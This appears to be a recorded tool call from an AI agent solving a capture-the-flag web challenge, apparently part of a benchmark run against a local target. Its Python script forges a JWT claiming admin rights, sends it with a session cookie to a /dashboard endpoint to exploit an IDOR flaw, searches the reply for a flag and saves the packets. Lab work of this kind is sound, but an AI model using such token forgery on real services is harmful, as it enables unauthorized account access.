# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PYEOF'\nimport base64, json, urllib.request, os\nout='/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed'\nos.makedirs(out, exist_ok=True)\ndef b64(d): return base64.urlsafe_b64encode(d).rstrip(b'=').decode()\nH=b64(json.dumps({'alg':'HS256','typ':'JWT'},separators=(',',':')).encode())\nP=b64(json.dumps({'username':'probe','user_id':10019,'user_type':'admin'},separators=(',',':')).encode())\ntok=H+'.'+P+'.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nsess='eyJ1c2VyX2lkIjoxMDAzMn0.aw5BKA.UZ4__SpUlTjsxuyxjcf3dtTzDrY'\nprint('TOKEN:',tok)\nreq_line='GET /dashboard HTTP/1.1'\nraw_req=(req_line+'\\r\\nHost: 127.0.0.1:32936\\r\\nUser-Agent: Mozilla/5.0\\r\\nCookie: auth_token=%s; session=%s\\r\\n\\r\\n'%(tok,sess))\nopen(out+'/idor_request.http','w').write(raw_req)\nreq=urllib.request.Request('http://127.0.0.1:32936/dashboard', headers={'Cookie':'auth_token=%s; session=%s'%(tok,sess),'User-Agent':'Mozilla/5.0'})\nr=urllib.request.urlopen(req, timeout=10)\nbody=r.read().decode('utf-8','replace')\nraw_resp='HTTP/1.1 %s %s\\r\\n'%(r.status,r.reason)+''.join('%s: %s\\r\\n'%(k,v) for k,v in r.headers.items())+'\\r\\n'+body\nopen(out+'/idor_response.http','w').write(raw_resp)\nprint('STATUS:',r.status)\nfor line in body.splitlines():\n    if 'card-title' in line or 'flag{' in line: print(line.strip())\nprint('saved:',out+'/idor_request.http', out+'/idor_response.http')\nPYEOF","timeout":60},"identifier":"reproduce_idor_and_save_packets"}
```

